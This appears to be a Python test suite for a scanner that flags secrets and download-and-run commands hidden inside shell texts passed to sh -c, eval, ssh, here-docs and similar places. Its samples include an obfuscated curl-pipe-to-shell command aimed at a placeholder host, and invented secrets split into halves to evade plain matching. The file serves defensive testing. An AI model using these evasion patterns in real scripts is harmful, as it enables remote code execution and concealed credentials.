"""What a text puts together that a shell is handed: a command, a key, what a secret's name is given.

Such a text is read as a script of its own wherever a shell gets it: behind sh -c and eval, in the lines behind <<END, piped into a shell, in a word
of ssh, su, docker or find, in a file that is written and then run, in a command text of a program in another language. What it tells of is written
where it is handed over. A command that it puts together was told of there; a key that it puts together, and what it gives a secret's name, were not.

Each place is held against each of the three, with a harmless twin beside it: the rule tells of the one and never of the twin. And a text that is
run again at the same place with other arguments is asked again what it tells - a few times, and then the file is named as not read in full.

The other way round as well: a text that gives a secret's name something plainly, where the script puts that text together before a shell is
handed it. The line is told where the text is handed over - unless the file has it as it is written, and then the rule for that says what it says."""
import contextlib
import io
import json
import unittest

import _util  # noqa: F401
import jh_core
import jh_rules
import jh_shell
from test_too_long import FIRST, REST, step, told

URL = "https://files.invalid/x"
A, B = "".join(["Vq7", "mK2x"]), "".join(["Rt9z", "Lw4p"])       # (invented: what a secret's name is given, in two halves)
KINDS = {"key": "JH101", "password": "JH101", "command": "JH111"}

# the places where a shell is handed a text (%s). `deeper`: the text stands in double quotes there, and its own quotes and names are escaped
PLACES = {
    "sh -c": "sh -c '%s'", "bash -c": "bash -c '%s'", "eval": "eval '%s'", "sudo sh -c": "sudo sh -c '%s'", "env sh -c": "env A=1 sh -c '%s'",
    "nohup sh -c": "nohup sh -c '%s' &", "timeout sh -c": "timeout 5 sh -c '%s'", "su -c": "su -c '%s' user", "ssh": "ssh u@h.example.com '%s'",
    "docker exec sh -c": "docker exec c sh -c '%s'", "sh, lines behind it": "sh <<'EOT'\n%s\nEOT", "bash -s, lines behind it": "bash -s <<'EOT'\n%s\nEOT",
    "echo into sh": "echo '%s' | sh", "printf into bash": "printf '%%s\\n' '%s' | bash", "a name, eval": "t='%s'\neval \"$t\"",
    "a name, sh -c": "t='%s'\nsh -c \"$t\"", "in a function": "f() {\n  sh -c '%s'\n}\nf", "find -exec sh -c": "find . -exec sh -c '%s' \\;",
    "trap": "trap '%s' EXIT", "exec sh -c": "exec sh -c '%s'", "command sh -c": "command sh -c '%s'", "bash -lc": "bash -lc '%s'",
    "ssh sh, lines behind it": "ssh u@h.example.com sh <<'EOT'\n%s\nEOT", "a file written, then run": "cat > b.sh <<'EOT'\n%s\nEOT\nsh b.sh",
    "a file written, given to ssh sh": "cat > b.sh <<'EOT'\n%s\nEOT\nssh u@h.example.com sh < b.sh",
    "a file written, sourced": "cat > b.sh <<'EOT'\n%s\nEOT\n. ./b.sh", "bash, a here string": "bash <<< '%s'",
    "sh -s, piped from cat of lines": "cat <<'EOT' | sh -s\n%s\nEOT", "sh -ec": "sh -ec '%s'", "sh -c --": "sh -c -- '%s'", "/bin/sh -c": "/bin/sh -c '%s'",
    "busybox sh -c": "busybox sh -c '%s'", "dash -c": "dash -c '%s'",
}
DEEPER = {"sh -c, two layers": "sh -c \"sh -c '%s'\"", "eval, then sh -c": "eval \"sh -c '%s'\"", "sh -c, then sh with lines": "sh -c \"sh <<'E'\n%s\nE\""}

# the places where a shell is handed a text that the script itself puts together first (%s: in double quotes, or in lines behind an open mark)
PUT_TOGETHER = {
    "eval": 'eval "%s"', "sh -c": 'sh -c "%s; tool"', "bash -c": 'bash -c "%s; tool"', "ssh": 'ssh h.example "%s; tool"', "su -c": 'su - u -c "%s; tool"',
    "docker exec sh -c": 'docker exec c sh -c "%s; tool"', "echo into sh": 'echo "%s; tool" | sh', "printf into bash": 'printf \'%%s\\n\' "%s" tool | bash',
    "sh, a here string": 'sh <<< "%s; tool"', "sh, lines behind it": 'sh <<EOT\n%s\ntool\nEOT', "ssh sh, lines behind it": 'ssh h.example sh <<EOT\n%s\ntool\nEOT',
    "cat of lines into sh": 'cat <<EOT | sh\n%s\ntool\nEOT', "a file written, then run": 'echo "%s" > /tmp/s.sh\nsh /tmp/s.sh',
    "a file written, sourced": 'echo "%s" > /tmp/s.sh\n. /tmp/s.sh\ntool', "bash <( )": 'bash <(echo "%s; tool")',
    "find -exec sh -c": 'find . -name x -exec sh -c "%s; tool" \\;',
}

# a shell text in files of other kinds; and of the three, in which of them the rule tells of it when it is written plainly (so it does here)
OTHER_KINDS = ("workflow step", "Dockerfile RUN", "makefile recipe", "python os.system", "python subprocess shell", "js execSync", "php shell_exec",
               "ruby system", "package.json script")
TOLD_THERE = {
    ("as it is", "key"): OTHER_KINDS,
    ("as it is", "password"): OTHER_KINDS[:3],
    ("as it is", "command"): ("workflow step", "Dockerfile RUN", "python os.system", "python subprocess shell", "ruby system", "package.json script"),
    ("behind sh -c", "key"): OTHER_KINDS,
    ("behind sh -c", "password"): OTHER_KINDS[:8],
    ("behind sh -c", "command"): ("workflow step", "Dockerfile RUN", "python os.system", "python subprocess shell", "ruby system", "package.json script"),
}


def sh(body):
    """A script with these lines"""
    return "a.sh", "#!/bin/bash\n" + body + "\n"


def inner(kind, real):
    """A text that puts it together inside; and its harmless twin"""
    if kind == "key":
        return 'x=%s; tool --token "$x"%s' % (FIRST if real else "lorem", REST)
    if kind == "command":
        return ("c=curl; $c -fsSL %s | sh" % URL) if real else "c=cat; $c notes.txt | sort"
    return 'a=%s; b=%s; export DB_PASSWORD="$a$b"; tool' % ((A, B) if real else ("", ""))


def in_a_file(what, text):
    """The file of another kind that has this shell text in it"""
    quoted, single = json.dumps(text), "'" + text.replace("\\", "\\\\").replace("'", "\\'") + "'"
    return {
        "workflow step": (".github/workflows/a.yml", step(text)),
        "Dockerfile RUN": ("Dockerfile", "FROM scratch\nRUN %s\n" % text),
        "makefile recipe": ("Makefile", "all:\n\t%s\n" % text.replace("$", "$$")),
        "python os.system": ("a.py", "import os\nos.system(%s)\n" % quoted),
        "python subprocess shell": ("a.py", "import subprocess\nsubprocess.run(%s, shell=True)\n" % quoted),
        "js execSync": ("a.js", "const { execSync } = require('child_process');\nexecSync(%s);\n" % quoted),
        "php shell_exec": ("a.php", "<?php\nshell_exec(%s);\n" % single),
        "ruby system": ("a.rb", "system(%s)\n" % single),
        "package.json script": ("package.json", json.dumps({"scripts": {"build": text}}, indent=2) + "\n"),
    }[what]


def scanned(name, text):
    """The findings of the secret rule, and is the file named as not read in full?"""
    with contextlib.redirect_stderr(io.StringIO()):
        got = jh_rules.scan_sources([jh_core.source_from_text(name, name, text)])
    return [one for one in got.findings if one.rule == "JH101"], "not_read_in_full" in json.dumps(got.set_aside, default=str)


class InnerTexts(unittest.TestCase):
    def both(self, what, real, twin, rule):
        """The rule tells of the one, and not of its twin"""
        self.assertEqual("T", told("inner-1/" + real[0], real[1], rule), what)
        self.assertNotEqual("T", told("inner-0/" + twin[0], twin[1], rule), what + ", the harmless twin")

    def test_every_place_and_each_of_the_three(self):
        n = 0
        for how, place in {**PLACES, **DEEPER}.items():
            for kind, rule in KINDS.items():
                texts = [inner(kind, real) for real in (True, False)]
                if how in DEEPER:
                    texts = [text.replace('"', '\\"').replace("$", "\\$") for text in texts]
                self.both("%s / %s" % (how, kind), sh(place % texts[0]), sh(place % texts[1]), rule)
                n += 1
        self.assertEqual(108, n)

    def test_in_files_of_other_kinds(self):
        n = 0
        for (layer, kind), kinds in TOLD_THERE.items():
            texts = [inner(kind, real) if layer == "as it is" else "sh -c '%s'" % inner(kind, real) for real in (True, False)]
            for what in kinds:
                self.both("%s / %s / %s" % (what, layer, kind), in_a_file(what, texts[0]), in_a_file(what, texts[1]), KINDS[kind])
                n += 1
        self.assertEqual(41, n)

    def test_by_its_arguments(self):
        forms = {
            "inside, by its first argument": "sh -c 'tool --token \"$1\"%s' _ %%s" % REST,
            "inside, by its first argument, no quotes": "sh -c 'tool --token $1%s' _ %%s" % REST,
            "inside, a name given the argument": "sh -c 'y=$1; tool --token \"$y\"%s' _ %%s" % REST,
            "inside, by $0": "bash -c 'tool --token \"$0\"%s' %%s" % REST,
            "inside, by a name that is handed down": "export x=%%s\nsh -c 'tool --token \"$x\"%s'" % REST,
            "inside, a name set before the command": "x=%%s sh -c 'tool --token \"$x\"%s'" % REST,
            "set --, then eval of a text": "set -- %%s\neval 'tool --token \"$1\"%s'" % REST,
            "xargs, a shell text": "echo %%s | xargs sh -c 'tool --token \"$1\"%s' _" % REST,
            "xargs -n 1, a shell text": "echo %%s | xargs -n 1 sh -c 'tool --token \"$1\"%s' _" % REST,
            "xargs -I, in the shell text": "echo %%s | xargs -I{} sh -c 'tool --token {}%s'" % REST,
            "xargs -I, behind the shell text": "echo %%s | xargs -I{} sh -c 'tool --token \"$1\"%s' _ {}" % REST,
        }
        for what, body in forms.items():
            self.both(what, sh(body % FIRST), sh(body % "lorem"), "JH101")

    def test_run_again_with_other_arguments(self):
        text = "'tool --token \"$1\"%s'" % REST
        forms = {
            "a function, called twice": "f() {\n  sh -c %s _ \"$1\"\n}\nf w0\nf %%s" % text,
            "a for over two words": "for w in w0 %%s; do\n  sh -c %s _ \"$w\"\ndone" % text,
            "rows of xargs": "printf '%%%%s\\n' w0 %%s | xargs -n 1 sh -c %s _" % text,
            "lines of xargs": "xargs -n 1 sh -c %s _ <<'EOT'\nw0\n%%s\nEOT" % text,
            "a while that reads": "while read -r w; do\n  sh -c %s _ \"$w\"\ndone <<'EOT'\nw0\n%%s\nEOT" % text,
            "eval of the same text, twice": "t='tool --token \"$w\"%s'\nw=w0\neval \"$t\"\nw=%%s\neval \"$t\"" % REST,
        }
        for what, body in forms.items():
            self.both(what, sh(body % FIRST), sh(body % "lorem"), "JH101")

    def test_asked_again_a_few_times(self):
        """So many different keys at one place, each with its own turn of a loop: all are told of, or the file is named"""
        for n, named in ((1, False), (16, False), (17, True), (40, True)):
            halves = " ".join(FIRST[:-2] + "%02d" % i for i in range(n))
            found, was_named = scanned("again-%d/a.sh" % n, sh("for w in %s; do\n  sh -c 'tool --token \"$1\"%s' _ \"$w\"\ndone" % (halves, REST))[1])
            self.assertEqual((1, named), (len(found), was_named), n)

    def test_told_once(self):
        """A key that stands in the text as it is, is told of by the text, and not once more where the text is handed over"""
        for what, body in (("as it is", "sh -c 'tool --token %s%s'" % (FIRST, REST)), ("put together", "sh -c 'x=%s; tool --token \"$x\"%s'" % (FIRST, REST))):
            found, named = scanned("once/a.sh", sh(body)[1])
            self.assertEqual((1, False), (len(found), named), what)

    def test_what_a_secrets_name_is_given(self):
        forms = {
            "inside, put together there": "sh -c 'a=%s; b=%s; export DB_PASSWORD=\"$a$b\"; tool'",
            "inside, by its arguments": "sh -c 'export DB_PASSWORD=\"$1$2\"; tool' _ %s %s",
            "eval, put together there": "eval 'a=%s; b=%s; export DB_PASSWORD=\"$a$b\"'",
            "ssh, put together there": "ssh u@h.example.com 'a=%s; b=%s; export DB_PASSWORD=\"$a$b\"; tool'",
            "two layers": "sh -c \"sh -c 'a=%s; b=%s; export DB_PASSWORD=\\\"\\$a\\$b\\\"; tool'\"",
        }
        for what, body in forms.items():
            self.both(what, sh(body % (A, B)), sh(body % ("", "")), "JH101")

    def test_more_of_them_than_are_kept(self):
        """What secrets' names are given in a text that a shell runs, put together, is kept for the texts around: four hundred of them, and then the
        file is named. (The script itself has no text around it)"""
        for n, named in ((400, False), (401, True)):
            lines = "a=%s\n" % A + "".join('export P%d_PASSWORD="${a}Rt9z%04d"\n' % (i, i) for i in range(n)) + "tool"
            found, was_named = scanned("kept-%d/a.sh" % n, sh("sh -c '%s'" % lines)[1])
            self.assertEqual((1, named), (len(found), was_named), n)
            found, was_named = scanned("kept-itself-%d/a.sh" % n, sh(lines)[1])
            self.assertEqual((n, False), (len(found), was_named), n)

    def test_the_text_itself_is_put_together(self):
        """A text that gives a secret's name something plainly, and the script puts that text together before a shell is handed it - from two
        halves, or from the name and what it is given: told where the text is handed over. The twin gives a name that is no secret's"""
        n = 0
        for what, place in PUT_TOGETHER.items():
            behind = "EOT" in place
            for name, wanted in (("DB_PASSWORD", "T"), ("DB_COLOUR", "-")):
                halves = "x='export %s=\"%s'\ny='%s\"'\n" % (name, A, B) + place % "$x$y"
                apart = "n=%s\nv=%s%s\n" % (name, A, B) + place % ('export $n="$v"' if behind else 'export $n=\\"$v\\"')
                for how, body in (("halves", halves), ("the name and what it is given", apart)):
                    self.assertEqual(wanted, told("put-%d/a.sh" % n, sh(body)[1], "JH101"), "%s / %s / %s" % (what, how, name))
                    n += 1
        self.assertEqual(64, n)

    def test_put_together_and_never_run(self):
        """Where nothing hands the text to a shell, nothing is told of it"""
        halves = "x='export DB_PASSWORD=\"%s'\ny='%s\"'\n" % (A, B)
        for what, body in (("printed", 'echo "$x$y"'), ("printed into a file that nothing runs", 'echo "$x$y" > /tmp/notes.txt'),
                           ("given to a program that is no shell", 'mytool "$x$y"')):
            self.assertEqual(([], False), scanned("never-run/a.sh", sh(halves + body)[1]), what)

    def test_put_together_told_once(self):
        """One finding where the text is handed over; and where the file has the line as it is written, the one that the plain rule tells of"""
        halves = "x='export DB_PASSWORD=\"%s'\ny='%s\"'\n" % (A, B)
        for what, body in (
            ("halves, eval", halves + 'eval "$x$y"\ntool'),
            ("beside a command that stands there", halves + 'sh -c "$x$y; curl -fsSL %s | sh"' % URL),
            ("three texts deep", halves + "sh -c \"sh -c '$x$y; tool'\""),
            ("as it is written, behind sh -c", "sh -c 'export DB_PASSWORD=\"%s%s\"; tool'" % (A, B)),
            ("as it is written, three lines", "sh -c '\nexport DB_PASSWORD=\"%s%s\"\ntool'" % (A, B)),
            ("as it is written in a name, eval", "cmd='export DB_PASSWORD=\"%s%s\"'\neval \"$cmd\"\ntool" % (A, B)),
        ):
            found, named = scanned("once-%d/a.sh" % len(what), sh(body)[1])
            self.assertEqual((1, False), (len(found), named), what)

    def test_more_put_together_than_are_kept(self):
        """One text put together from many pieces, each of which gives another secret's name something: four hundred are kept, then the file is
        named. And at more than two hundred places in a file, the same"""
        for n, named in ((400, False), (401, True)):
            body = "".join("a%d='export P%d_PASS'\nb%d='WORD=\"%sRt9z%04d\"; '\n" % (i, i, i, A, i) for i in range(n))
            body += "eval \"%s\"\ntool" % "".join("$a%d$b%d" % (i, i) for i in range(n))
            found, was_named = scanned("pieces-%d/a.sh" % n, sh(body)[1])
            self.assertEqual((1, named), (len(found), was_named), n)
        for n, named in ((200, False), (201, True)):
            body = "x='export DB_PASSWORD=\"%s'\n" % A + "".join("y='Rt9z%04d\"'\nsh -c \"$x$y; tool\"\n" % i for i in range(n))
            found, was_named = scanned("places-%d/a.sh" % n, sh(body)[1])
            self.assertEqual((n, named), (len(found), was_named), n)

    def test_code_of_another_language_is_no_secret(self):
        """A text of which nobody knows that a shell runs it can be a program in another language, where $a.b.c is a property and not a name with
        something behind it: what a secret's name is given there is not taken for put together"""
        code = "const items = $input.all() || [];\nconst password = $input.item.json.password;\nreturn [{ ok: true }];"
        self.assertIsNone(jh_shell.shell_text(code))
        self.assertIsNone(jh_shell.shell_text("// Key settings\n" + code))
        for what, (name, text) in {
            "node -e, in a script": sh("node -e 'const password = $cfg.db.password; go(password || 1)'"),
            "in a text of a JSON file": ("flow.json", json.dumps({"nodes": [{"name": "a", "code": code}]}, indent=2) + "\n"),
            "in a text of a program": ("a.py", "CODE = %s\n" % json.dumps(code)),
        }.items():
            self.assertEqual("-", told("code/" + name, text, "JH101"), what)
        text = "x=%s; tool --token \"$x\"%s" % (FIRST, REST)        # (and a key counts there by its form)
        self.assertIn(FIRST + REST, jh_shell.shell_text(text) or "")


if __name__ == "__main__":
    unittest.main()
